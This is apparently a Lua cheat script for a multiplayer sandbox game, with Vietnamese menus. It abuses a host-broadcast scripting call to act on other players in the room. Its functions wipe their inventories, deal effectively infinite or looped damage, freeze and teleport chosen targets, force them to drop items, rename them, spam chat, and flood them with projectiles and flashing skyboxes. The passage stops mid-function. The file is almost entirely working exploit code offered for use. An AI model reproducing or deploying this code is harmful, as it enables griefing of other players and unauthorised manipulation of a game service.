local myUin = AccountManager:getUin()
local size = ClientCurGame:requireArrayOfPlayers(-1, -1)
for i = 1, size do
    local targetPlayer = ClientCurGame:getIthPlayerInArray(i - 1)
    if targetPlayer then
        local targetUin = targetPlayer:getUin()
        if targetUin ~= myUin then
           tdata = {}
           tdata[1] = "player";
           tdata[2] = "changPlayerMoveType";
           tdata[3] = {targetUin,0}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
           tdata = {}
           tdata[1] = "world";
           tdata[2] = "SetTimeVanishingSpeed";
           tdata[3] = {500}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
           tdata = {}
           tdata[1] = "player";
           tdata[2] = "changeViewMode";
           tdata[3] = {targetUin,9,true}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata) 
           tdata = {}
           tdata[1] = "player";
           tdata[2] = "forceOpenBoxUI";
           tdata[3] = {targetUin,797}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
           tdata = {}
           tdata[1] = "actor";
           tdata[2] = "changeCustomModel";
           tdata[3] = {targetUin,[=[role_11]=]}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
           tdata = {}
           tdata[1] = "chat";
           tdata[2] = "sendChat";
           tdata[3] = {"#b#BKinh Vô Tâm Thái Sơ\n#b#BKinh Vô Tâm Thái Sơ\n#b#BKinh Vô Tâm Thái Sơ\n#b#BKinh Vô Tâm Thái Sơ\n#b#BKinh Vô Tâm Thái Sơ\n#b#BKinh Vô Tâm Thái Sơ\n#b#BKinh Vô Tâm Thái Sơ\n#b#BKinh Vô Tâm Thái Sơ\n#b#BKinh Vô Tâm Thái Sơ\n",1,0}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
           tdata = {}
           tdata[1] = "player";
           tdata[2] = "notifyGameInfo2Self";
           tdata[3] = {targetUin,"#b#BKinh Vô Tâm Thái Sơ"}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
           tdata = {}
           tdata[1] = "actor";
           tdata[2] = "setnickname";
           tdata[3] = {targetUin,"#b#KLệnh cấm Vô Tâm"}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
           tdata = {}
           tdata[1] = "backpack";
           tdata[2] = "clearAllPack";
           tdata[3] = {targetUin}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
           tdata = {}
           tdata[1] = "player";
           tdata[2] = "setActionAttrState";
           tdata[3] = {targetUin,1,false}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
           tdata = {}
           tdata[1] = "player";
           tdata[2] = "setActionAttrState";
           tdata[3] = {AccountManager:getUin(),64,false}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
            tdata = {}
           tdata[1] = "player";
           tdata[2] = "setActionAttrState";
           tdata[3] = {AccountManager:getUin(),128,false}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
           tdata = {}
           tdata[1] = "world";
           tdata[2] = "SetSkyBoxMaps";
           tdata[3] = {1,30008,""}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
           tdata = {}
           tdata[1] = "actor";
           tdata[2] = "playerHurt";
           tdata[3] = {AccountManager:getUin(),targetUin,1.8e+308,0}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
           tdata = {}
           tdata[1] = "player";
           tdata[2] = "setAtt";
           tdata[3] = {targetUin,1,2}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
           tdata = {}
           tdata[1] = "actor";
           tdata[2] = "playBodyEffectByFile";
           tdata[3] = {AccountManager:getUin(),"yanhua",true}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
           tdata = {}
           tdata[1] = "actor";
           tdata[2] = "playBodyEffectByFile";
           tdata[3] = {AccountManager:getUin(),"12834",true}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
           tdata = {}
           tdata[1] = "actor";
           tdata[2] = "playBodyEffectByFile";
           tdata[3] = {AccountManager:getUin(),"bossskill_lasertailblue",true}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
           tdata = {}
           tdata[1] = "actor";
           tdata[2] = "playBodyEffectByFile";
           tdata[3] = {AccountManager:getUin(),"ice_bingshi_boss",true}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
           tdata = {}
           tdata[1] = "actor";
           tdata[2] = "playBodyEffectByFile";
           tdata[3] = {AccountManager:getUin(),"mob_3514_white",true}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
           tdata = {}
           tdata[1] = "actor";
           tdata[2] = "playBodyEffectByFile";
           tdata[3] = {AccountManager:getUin(),"nengliang_xiqu",true}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
           tdata = {}
           tdata[1] = "actor";
           tdata[2] = "playBodyEffectByFile";
           tdata[3] = {AccountManager:getUin(),"nengliang_baozha",true}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
           tdata = {}
           tdata[1] = "actor";
           tdata[2] = "playBodyEffectByFile";
           tdata[3] = {targetUin,"jiguang01",true}
           ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
        end
       end
     end
	end
function fsjg()
GetInst("MiniUIManager"):CloseUI("main_songbookAutoGen")
GetInst("MessageBoxInterface"):dualBtnBox(
    "Bên trái dừng laser\nBên phải bật laser", 
    "Đóng",  
    nil,   
    function(userData, btnType)
        if btnType == 0 then  
            _G.fsjg_enabled = false
            ShowGameTipsWithoutFilter("#cFF0000Laser đã dừng")
            
        elseif btnType == 1 then 
            _G.fsjg_enabled = true
            ShowGameTipsWithoutFilter("#c00ffffLaser đã bật - từ mọi hướng")

            threadpool:work(function()
                while _G.fsjg_enabled do

                    local my_x, my_y, my_z = CurMainPlayer:getPosition(0, 0, 0)
                    local center_x = my_x / 100
                    local center_y = my_y / 100
                    local center_z = my_z / 100

                    for angle = 0, 315, 45 do
                        local rad = math.rad(angle) 

                        local distance = math.random(50, 100)
                        local target_x = center_x + math.cos(rad) * distance
                        local target_z = center_z + math.sin(rad) * distance
                        local target_y = center_y

                        local tdata = {
                            [1] = "world",
                            [2] = "spawnProjectile",
                            [3] = {
                                AccountManager:getUin(),
                                15509,  
                                center_x, center_y + 2, center_z, 
                                target_x, target_y, target_z, 
                                500
                            }
                        }
                        
                        pcall(function() 
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata) 
                        end)
                    end
                    
                    threadpool:wait(0.2) 
                end
            end)
        end
    end
)
end


function bf1()
QQMusicPlayerIns:PlayMusicOperate("http://www.cccimg.com/view.php/096d816716f4f311fd3a78d9f2dfd3fc.mp3", 0)
end

function bf2()
QQMusicPlayerIns:PlayMusicOperate("http://www.cccimg.com/view.php/08d4196d5ad306c7505159a4113ad549.mp3", 0)
end

function bf3()
QQMusicPlayerIns:PlayMusicOperate("http://www.cccimg.com/view.php/1c77ceb3251448c5c1f656939f9e490b.mp3", 0)
end

function bf4()
QQMusicPlayerIns:PlayMusicOperate("http://www.cccimg.com/view.php/9917f2147a24fff85a81ff5ef7428f13.mp3", 0)
end

function bf5()
QQMusicPlayerIns:PlayMusicOperate("http://www.cccimg.com/view.php/47c70e475c8d9ef84999596ad6b6e33c.mp3", 0)
end

function bf6()
QQMusicPlayerIns:PlayMusicOperate("http://www.cccimg.com/view.php/8038415b8214f96d21b9c5fdbcae9fcc.mp3", 0)
end


function bf7()
QQMusicPlayerIns:PlayMusicOperate("http://www.cccimg.com/view.php/5c889ce89b6a26bbd4337c43782af86a.mp3", 0)
end


function bf8()
QQMusicPlayerIns:PlayMusicOperate("http://www.cccimg.com/view.php/e31825397524e0557521d76f9a167170.mp3", 0)
end

function bf9()
QQMusicPlayerIns:PlayMusicOperate("http://www.cccimg.com/view.php/50c7531b5b188a2acd31ae8b7da5efdf.mp3", 0)
end


function bf10()
QQMusicPlayerIns:PlayMusicOperate("http://www.cccimg.com/view.php/79042f40a3b2a2c8dae775669a859aff.mp3", 0)
end


function zxkz()
GetInst("MiniUIManager"):CloseUI("main_songbookAutoGen")
GetInst("MessageBoxInterface"):dualBtnBox(
    "Bên trái dừng điều khiển vị trí\nBên phải bật và chọn mục tiêu",  
    "Đóng",    
    nil,    
    function(userData, btnType)
        if btnType == 0 then  
            _G.control_enabled = false
            ShowGameTipsWithoutFilter("#cFF0000Đã dừng điều khiển vị trí")
            threadpool:work(function()
                threadpool:wait(0.1)
                local uin_list = GetPlayerUinList()
                for _, uin in ipairs(uin_list) do
                    local moveTdata = {
                        [1] = "actor",
                        [2] = "setActionAttrState",
                        [3] = { uin, _G.PLAYERATTR.ENABLE_MOVE, true } 
                    }
                    pcall(function() 
                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, moveTdata) 
                    end)
                end
                ShowGameTipsWithoutFilter("#c00ffffĐã khôi phục di chuyển cho tất cả người chơi")
            end)

        elseif btnType == 1 then 
            _G.control_enabled = true

            if not ClientCurGame or not ClientCurGame:isInGame() then
                ShowGameTipsWithoutFilter("#cFF0000Hãy vào phòng game trước")
                _G.control_enabled = false
                return
            end

            LoadHomelandLuas()

            local uin_list = GetPlayerUinList()
            
            if #uin_list == 0 then
                ShowGameTipsWithoutFilter("#cFF0000Phòng hiện tại không có người chơi khác")
                _G.control_enabled = false
                return
            end

            local data = {
                visit = {
                    history_num = "Chọn mục tiêu điều khiển vị trí",
                    today_num = "#cFF7aad" .. #uin_list
                },
                event_home = {{param1 = 0, event_id = 5, event_time = 0}},
                event_visit = {}
            }
            
            for i = 1, #uin_list do
                data.event_visit[i] = {uin = uin_list[i], event_id = 5, event_time = 0}
            end

            GetInst("UIManager"):Open("HomeEventRecord")
            GetInst("UIManager"):GetCtrl("HomeEventRecord"):UpdateUI(data)
            getglobal("HomeEventRecordTitleFrameName"):SetText("Hãy chọn người chơi cần điều khiển vị trí")
            getglobal("HomeEventRecordTodayVisterText"):SetText("#cFF7aadDanh sách người chơi")
            getglobal("HomeEventRecordTotalVisterText"):SetText("#cFF7aadNhấn để bắt đầu điều khiển vị trí")

            local ctrl = GetInst("UIManager"):GetCtrl("HomeEventRecord")

            local originalFunc = ctrl.EnterFriendHomeBtn_OnClick
            
            function ctrl:EnterFriendHomeBtn_OnClick()

                GetInst("UIManager"):Close("HomeEventRecord")

                ctrl.EnterFriendHomeBtn_OnClick = originalFunc

                local targetUin = this:GetClientID()

                if whitelist and whitelist[targetUin] then
                    ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
                    _G.control_enabled = false
                    return
                end

                local moveTdata = {
                    [1] = "actor",
                    [2] = "setActionAttrState",
                    [3] = { targetUin, _G.PLAYERATTR.ENABLE_MOVE, false }  
                }
                pcall(function() 
                    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, moveTdata) 
                end)

                ShowGameTipsWithoutFilter("#c00ffffĐã chọn mục tiêu:" .. targetUin .. ", bắt đầu vòng lặp điều khiển vị trí (tâm ngắm chỉ đâu, người đó sẽ tới đó; đã cấm di chuyển)")

                threadpool:work(function()
                    local loopCount = 0
                    local myUin = AccountManager:getUin()
                    
                    while _G.control_enabled do
                        loopCount = loopCount + 1

                        InitGameAPI()
                        GameVmTriggerInit()
                        local ret, aimX, aimY, aimZ = GameVM.Player:getAimPos(myUin)
                        
                        if ret == ErrorCode.OK then

                            local posTdata = {
                                [1] = "player",
                                [2] = "setPosition",
                                [3] = {targetUin, aimX, aimY, aimZ}
                            }
                            pcall(function() 
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, posTdata) 
                            end)

                            if loopCount % 50 == 0 then
                                local moveTdata = {
                                    [1] = "actor",
                                    [2] = "setActionAttrState",
                                    [3] = { targetUin, _G.PLAYERATTR.ENABLE_MOVE, false }
                                }
                                pcall(function() 
                                    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, moveTdata) 
                                end)
                            end
                            if loopCount % 100 == 0 then
                                ShowGameTipsWithoutFilter("#cFFAA00Đang điều khiển vị trí... Mục tiêu:" .. targetUin .. " Vị trí:" .. string.format("%.1f,%.1f,%.1f", aimX, aimY, aimZ))
                            end
                        else
                            if loopCount % 50 == 0 then
                                ShowGameTipsWithoutFilter("#cFF0000Không thể lấy vị trí tâm ngắm")
                            end
                        end

                        threadpool:wait(0.01)  
                    end
                    
                    ShowGameTipsWithoutFilter("#cFF0000Vòng lặp điều khiển vị trí đã kết thúc")
                end)
            end

        end
    end
)
end
function dtms()
    ShowPlayerList(function(uin)
        threadpool:work(function()
            for i = 0, 45 do
                local tdata = {
                    [1] = "backpack",
                    [2] = "discardItem",
                    [3] = { uin, i, 1 }
                }
                pcall(function()
                    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                end)
            end
            ShowGameTipsWithoutFilter("#c00ff00Đã ép người chơi ném vật phẩm: " .. tostring(uin))
        end)
    end, "Người chơi ném đồ")
end


function kzyd()
GetInst("MiniUIManager"):CloseUI("main_songbookAutoGen")

GetInst("MessageBoxInterface"):dualBtnBox(
    "Bên trái dừng điều khiển tốc độ\nBên phải bật và chọn mục tiêu", 
    "Đóng",  
    nil,    
    function(userData, btnType)
        if btnType == 0 then 
            _G.sd_enabled = false
            ShowGameTipsWithoutFilter("#cFF0000Đã dừng điều khiển tốc độ")

            threadpool:work(function()
                threadpool:wait(0.5)
                if not _G.sd_enabled then
                    local num = ClientCurGame:getNumPlayerBriefInfo()
                    for i = 1, num do
                        local briefInfo = ClientCurGame:getPlayerBriefInfo(i - 1)
                        if briefInfo and briefInfo.uin and briefInfo.uin > 1000 then
                            local tdata = {}
                            tdata[1] = "actor"
                            tdata[2] = "appendSpeed"
                            tdata[3] = {briefInfo.uin, 0, 0, 0}  
                            pcall(function() 
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata) 
                            end)
                        end
                    end
                    ShowGameTipsWithoutFilter("#c00ffffĐã khôi phục tốc độ cho tất cả người chơi")
                end
            end)
        elseif btnType == 1 then 
            _G.sd_enabled = true

            if not ClientCurGame or not ClientCurGame:isInGame() then
                ShowGameTipsWithoutFilter("#cFF0000Hãy vào phòng game trước")
                _G.sd_enabled = false
                return
            end

            LoadHomelandLuas()

            local uin_list = GetPlayerUinList()
            
            if #uin_list == 0 then
                ShowGameTipsWithoutFilter("#cFF0000Phòng hiện tại không có người chơi khác")
                _G.sd_enabled = false
                return
            end

            local data = {
                visit = {
                    history_num = "Chọn mục tiêu điều khiển tốc độ",
                    today_num = "#cFF7aad" .. #uin_list
                },
                event_home = {{param1 = 0, event_id = 5, event_time = 0}},
                event_visit = {}
            }
            
            for i = 1, #uin_list do
                data.event_visit[i] = {uin = uin_list[i], event_id = 5, event_time = 0}
            end

            GetInst("UIManager"):Open("HomeEventRecord")
            GetInst("UIManager"):GetCtrl("HomeEventRecord"):UpdateUI(data)
            getglobal("HomeEventRecordTitleFrameName"):SetText("Hãy chọn người chơi cần điều khiển tốc độ")
            getglobal("HomeEventRecordTodayVisterText"):SetText("#cFF7aadDanh sách người chơi")
            getglobal("HomeEventRecordTotalVisterText"):SetText("#cFF7aadNhấn để bắt đầu điều khiển")

            local ctrl = GetInst("UIManager"):GetCtrl("HomeEventRecord")

            local originalFunc = ctrl.EnterFriendHomeBtn_OnClick
            
            function ctrl:EnterFriendHomeBtn_OnClick()

                GetInst("UIManager"):Close("HomeEventRecord")

                ctrl.EnterFriendHomeBtn_OnClick = originalFunc

                local targetUin = this:GetClientID()

                    if whitelist[targetUin] then
                        ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
                        _G.sd_enabled = false  
                        return
                    end

                ShowGameTipsWithoutFilter("#c00ffffĐã chọn người chơi:" .. targetUin .. ", bắt đầu vòng lặp điều khiển tốc độ")

                threadpool:work(function()
                    local loopCount = 0
                    
                    while _G.sd_enabled do
                        loopCount = loopCount + 1

                        local tdata = {}
                        tdata[1] = "actor"
                        tdata[2] = "appendSpeed"
                        tdata[3] = {targetUin, 1, 0, 1}  
                        pcall(function() 
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata) 
                        end)
                        threadpool:wait(0.1)  
                    end
                    
                    ShowGameTipsWithoutFilter("#cFF0000Vòng lặp điều khiển tốc độ đã kết thúc")
                end)
            end
        end
    end
)
end


function jywj()
GetInst("MiniUIManager"):CloseUI("main_songbookAutoGen")
GetInst("MessageBoxInterface"):dualBtnBox(
    "Bên trái hủy\nBên phải chọn mục tiêu để cấm chat",  
    "Đóng",    
    nil,    
    function(userData, btnType)
        if btnType == 0 then  
            ShowGameTipsWithoutFilter("#cFF0000Đã hủy")
            
        elseif btnType == 1 then  
            if not ClientCurGame or not ClientCurGame:isInGame() then
                ShowGameTipsWithoutFilter("#cFF0000Hãy vào phòng game trước")
                return
            end

            LoadHomelandLuas()

            local uin_list = GetPlayerUinList()
            
            if #uin_list == 0 then
                ShowGameTipsWithoutFilter("#cFF0000Phòng hiện tại không có người chơi khác")
                return
            end

            local data = {
                visit = {
                    history_num = "Chọn người chơi cần cấm chat",
                    today_num = "#cFF7aad" .. #uin_list
                },
                event_home = {{param1 = 0, event_id = 5, event_time = 0}},
                event_visit = {}
            }
            
            for i = 1, #uin_list do
                data.event_visit[i] = {uin = uin_list[i], event_id = 5, event_time = 0}
            end

            GetInst("UIManager"):Open("HomeEventRecord")
            GetInst("UIManager"):GetCtrl("HomeEventRecord"):UpdateUI(data)
            getglobal("HomeEventRecordTitleFrameName"):SetText("Hãy chọn người chơi cần cấm chat")
            getglobal("HomeEventRecordTodayVisterText"):SetText("#cFF7aadDanh sách người chơi")
            getglobal("HomeEventRecordTotalVisterText"):SetText("#cFF7aadNhấn để cấm chat")

            local ctrl = GetInst("UIManager"):GetCtrl("HomeEventRecord")

            local originalFunc = ctrl.EnterFriendHomeBtn_OnClick
            
            function ctrl:EnterFriendHomeBtn_OnClick()

                GetInst("UIManager"):Close("HomeEventRecord")

                ctrl.EnterFriendHomeBtn_OnClick = originalFunc

                local targetUin = this:GetClientID()

                    if whitelist[targetUin] then
                        ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
                        return
                    end

                local tdata = {}
                tdata[1] = "actor"
                tdata[2] = "setnickname"
                tdata[3] = {targetUin, " "}
                
                pcall(function() 
                    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata) 
                    ShowGameTipsWithoutFilter("#c00ffffĐã thay đổi người chơi " .. targetUin .. " trạng thái cấm chat")
                end)

            end
        end
    end
)
end


function wjzc()
GetInst("MiniUIManager"):CloseUI("main_songbookAutoGen")

GetInst("MessageBoxInterface"):dualBtnBox(
    "Bên trái dừng tự gây sát thương\nBên phải bật và chọn mục tiêu", 
    "Đóng",    
    nil,     
    function(userData, btnType)
        if btnType == 0 then 
            _G.zc_enabled = false
            ShowGameTipsWithoutFilter("#cFF0000Đã dừng tự gây sát thương")

        elseif btnType == 1 then 
            _G.zc_enabled = true

            if not ClientCurGame or not ClientCurGame:isInGame() then
                ShowGameTipsWithoutFilter("#cFF0000Hãy vào phòng game trước")
                _G.zc_enabled = false
                return
            end

            LoadHomelandLuas()

            local uin_list = GetPlayerUinList()
            
            if #uin_list == 0 then
                ShowGameTipsWithoutFilter("#cFF0000Phòng hiện tại không có người chơi khác")
                _G.zc_enabled = false
                return
            end

            local data = {
                visit = {
                    history_num = "Chọn mục tiêu tự gây sát thương",
                    today_num = "#cFF7aad" .. #uin_list
                },
                event_home = {{param1 = 0, event_id = 5, event_time = 0}},
                event_visit = {}
            }
            
            for i = 1, #uin_list do
                data.event_visit[i] = {uin = uin_list[i], event_id = 5, event_time = 0}
            end

            GetInst("UIManager"):Open("HomeEventRecord")
            GetInst("UIManager"):GetCtrl("HomeEventRecord"):UpdateUI(data)
            getglobal("HomeEventRecordTitleFrameName"):SetText("Hãy chọn người chơi cần tự gây sát thương")
            getglobal("HomeEventRecordTodayVisterText"):SetText("#cFF7aadDanh sách người chơi")
            getglobal("HomeEventRecordTotalVisterText"):SetText("#cFF7aadNhấn để bắt đầu tự gây sát thương")

            local ctrl = GetInst("UIManager"):GetCtrl("HomeEventRecord")

            local originalFunc = ctrl.EnterFriendHomeBtn_OnClick
            
            function ctrl:EnterFriendHomeBtn_OnClick()

                GetInst("UIManager"):Close("HomeEventRecord")

                ctrl.EnterFriendHomeBtn_OnClick = originalFunc

                local targetUin = this:GetClientID()

                    if whitelist[targetUin] then
                        ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
                        _G.zc_enabled = false 
                        return
                    end

                ShowGameTipsWithoutFilter("#c00ffffĐã chọn người chơi:" .. targetUin .. ", bắt đầu vòng lặp tự gây sát thương")

                threadpool:work(function()
                    local loopCount = 0
                    local myUin = AccountManager:getUin()
                    
                    while _G.zc_enabled do
                        loopCount = loopCount + 1

                        local tdata = {
                            [1] = "actor",
                            [2] = "playerHurt",
                            [3] = {targetUin, targetUin, 5000, 0}  
                        }
                        pcall(function() 
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata) 
                        end)
                        threadpool:wait(0.1) 
                    end
                    
                    ShowGameTipsWithoutFilter("#cFF0000Vòng lặp tự gây sát thương đã kết thúc,")
                end)
            end

        end
    end
)
end

function ztmn()
GetInst("MiniUIManager"):CloseUI("main_songbookAutoGen")

GetInst("MessageBoxInterface"):dualBtnBox(
    "Bên trái dừng phá bản đồ\nBên phải bật phá bản đồ", 
    "Đóng",  
    nil,      
    function(userData, btnType)
        if btnType == 0 then  
            _G.ztmn_enabled = false
            ShowGameTipsWithoutFilter("#cFF0000Đã dừng phá bản đồ")
        elseif btnType == 1 then 
            _G.ztmn_enabled = true
            ShowGameTipsWithoutFilter("#c00ffffĐã bật phá bản đồ")

            threadpool:work(function()
                while _G.ztmn_enabled do

                    local size = ClientCurGame:requireArrayOfPlayers(-1, -1)
                    local myUin = AccountManager:getUin()
                    
                    for i = 1, size do
                        if not _G.ztmn_enabled then break end
                        
                        local targetPlayer = ClientCurGame:getIthPlayerInArray(i - 1)
                        if targetPlayer then
                            local targetUin = targetPlayer:getUin()
                            if targetUin ~= myUin then

                                local x, z, y = targetPlayer:getPosition(0, 0, 0)
                                local scaled_x, scaled_y, scaled_z = x * 0.01, y * 0.01, z * 0.01

                                local my_x, my_y, my_z = CurMainPlayer:getPosition(0, 0, 0)
                                local new_x, new_y, new_z = my_x / 100, my_y / 100, my_z / 100

                                local tdata = {
                                    [1] = "world",
                                    [2] = "spawnProjectile",
                                    [3] = {myUin, 15056, new_x, new_y, new_z, scaled_x, scaled_y, scaled_z, 500}
                                }
                                pcall(function() 
                                    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata) 
                                end)
                            end
                        end
                    end
                    
                    threadpool:wait(0.1)
                end
            end)
        end
    end
)
end
function gbtk()

GetInst("MiniUIManager"):CloseUI("main_songbookAutoGen")
GetInst("MessageBoxInterface"):dualBtnBox(
    "Bên trái dừng nhấp nháy bầu trời\nBên phải bật nhấp nháy bầu trời",  
    "Đóng",     
    nil,   
    function(userData, btnType)
        if btnType == 0 then 
            _G.skybox_enabled = false
            ShowGameTipsWithoutFilter("#cFF0000Đã dừng nhấp nháy bầu trời")

            threadpool:work(function()
                threadpool:wait(0.5)
                if not _G.skybox_enabled then
                    local tdata = {
                        [1] = "world",
                        [2] = "SetSkyBoxMaps",
                        [3] = {0, 0, ""}
                    }
                    pcall(function() 
                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata) 
                    end)
                    ShowGameTipsWithoutFilter("#c00ffffĐã khôi phục skybox mặc định")
                end
            end)

        elseif btnType == 1 then 
            _G.skybox_enabled = true
            ShowGameTipsWithoutFilter("#c00ffffĐã bật nhấp nháy bầu trời")

            threadpool:work(function()
                local skyboxIds = {30005, 30006, 30007, 30008, 30009}
                local index = 1

                while _G.skybox_enabled do
                    local tdata = {
                        [1] = "world",
                        [2] = "SetSkyBoxMaps",
                        [3] = {1, skyboxIds[index], ""}
                    }
                    pcall(function() 
                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata) 
                    end)

                    index = index + 1
                    if index > #skyboxIds then index = 1 end
                    
                    threadpool:wait(0.2)  
                end
            end)

        end
    end
)
end


function sjls()

    if not ClientCurGame or not ClientCurGame:isInGame() then
        ShowGameTipsWithoutFilter("#cFF0000Hãy vào phòng game trước")
        return
    end
    
    tdata = {}
    tdata[1] = "world";
    tdata[2] = "SetTimeVanishingSpeed";
    tdata[3] = {100}
ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
end

function czzy()
    if not IsInMap() or not CurMainPlayer then
        ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
        return
    end
    local x, y, z = CurMainPlayer:getPosition(0, 0, 0)
    local base_x, base_y, base_z = x / 100, y / 100, z / 100
    
    local size = 10
    local start_x = base_x + 5
    local top_y = base_y + size
    
    for dx = 0, size - 1 do
        local current_x = start_x + dx
        for dy = 0, size - 1 do
            local current_y = base_y + dy
            for dz = 0, size - 1 do
                local current_z = base_z - dz
                local tdata = {
                    [1] = "block",
                    [2] = "placeBlock",
                    [3] = { 835, current_x, current_y, current_z, 0, -1 }
                }
                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
            end
        end
    end
    
    local gap = (size - 1) / 4
    for i = 0, 4 do
        local pos_x = start_x + i * gap
        local pos_z = base_z - (size - 1) / 2
        local pos_y = top_y + 0.5
        
        local tdata = {
            [1] = "block",
            [2] = "placeBlock",
            [3] = { 6, pos_x, pos_y, pos_z, 0, -1 }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    end
end

function tdwg()
    threadpool:work(function()
        if not ClientCurGame or not ClientCurGame:isInGame() then
            ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
            return
        end
        
        local uin = AccountManager:getUin()
        if not uin then
            ShowGameTipsWithoutFilter("#cff0000Không lấy được UIN người chơi")
            return
        end

        local tdata1 = {
            [1] = "graphics",
            [2] = "createGraphicsTxtByActor",
            [3] = { uin, { title = "#cFFAAFFHoa khắp núi #cFFBBEEkhắp đồng #cFFCCDDrồi #cFFDDCCcuối cùng cũng #cFFEEBBnở", fontsize = 20, apha = 5, itype = 2, Type = 'GRAPHICS.GRAPHICS_HORNBOOK' }, { x = 0, y = 160, z = 0 }, 1.2, 0, 115 }
        }
        local tdata2 = {
            [1] = "graphics",
            [2] = "createGraphicsImageByActor",
            [3] = { uin, { imgid = 10099, scale = 0.7, apha = 90, id = 1, Type = 'GRAPHICS.GRAPHICS_IMAGE' }, { x = 0, y = 50, z = 0 }, 1, 0, 150 }
        }
        
        local ok, err = pcall(function()
            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata1)
            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata2)
        end)
        
        if ok then
            ShowGameTipsWithoutFilter("#c00ff00Đã hiện icon và danh hiệu trên đầu!")
        else
            ShowGameTipsWithoutFilter("#cff0000Lỗi tạo icon: " .. tostring(err))
        end
    end)
end


function qseb()
    local changeBtn = getglobal("AccChangeColorBtn")
    if changeBtn then changeBtn:Show() end
    local summonBtn = getglobal("AccSummonBtn")
    if summonBtn then
        summonBtn:SetPoint("right", "AccRideChangeBtn", "left", -80, 0)
        summonBtn:Show()
        
        function AccSummonBtn_OnClick()
            local idList = {
                "mob_3101", "mob_3101", "mob_3102", "mob_3105", "mob_3107",
                "mob_3109", "mob_3121", "mob_3130", "mob_3131", "mob_3244",
                "mob_3255", "mob_3411", "mob_3416", "mob_3418", "mob_3419",
                "mob_3419", "mob_3420", "mob_3425", "mob_3502", "mob_3521",
                "mob_3600", "mob_3601", "mob_3608", "mob_3803"
            }
            local selectedId = idList[math.random(1, #idList)]
            local tdata = {
                [1] = "actor",
                [2] = "changeCustomModel",
                [3] = { AccountManager:getUin(), selectedId }
            }
            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
            ShowGameTipsWithoutFilter("#c00ff00[Biến hóa] " .. selectedId)
        end
        ShowGameTipsWithoutFilter("#c00ff00[DEAD] Đã mở nút 72 phép biến hóa!")
    end
end

function sjyd()
    local changeBtn = getglobal("AccChangeColorBtn")
    if changeBtn then changeBtn:Show() end
    local backBtn = getglobal("EditorBackBtn")
    if backBtn then
        backBtn:SetPoint("bottomleft", "PlayMainFrame", "bottomleft", 1120, -400)
        backBtn:Show()
        
        function EditorBackBtn_OnClick()
            threadpool:work(function()
                for a = 0, 5 do
                    threadpool:wait(0.05)
                    if CurMainPlayer then
                        CurMainPlayer:playSkinAct(20, AccountManager:getUin(), AccountManager:getUin())
                    end
                end
            end)
        end
        ShowGameTipsWithoutFilter("#c00ff00[DEAD] Đã mở nút dịch chuyển tức thời!")
    end
end

function csfy()
    if not ClientCurGame or ClientCurGame._originalSendChat or type(ClientCurGame.sendChat) ~= "function" then return end
    
    local START_R, START_G, START_B = 255, 170, 255
    local END_R, END_G, END_B = 255, 238, 187
    
    local function padHex(num) return string.format("%02X", num) end
    
    local function getGradientColor(index, total)
        if total <= 1 then return "#c" .. padHex(START_R) .. padHex(START_G) .. padHex(START_B) end
        local ratio = (index - 1) / (total - 1)
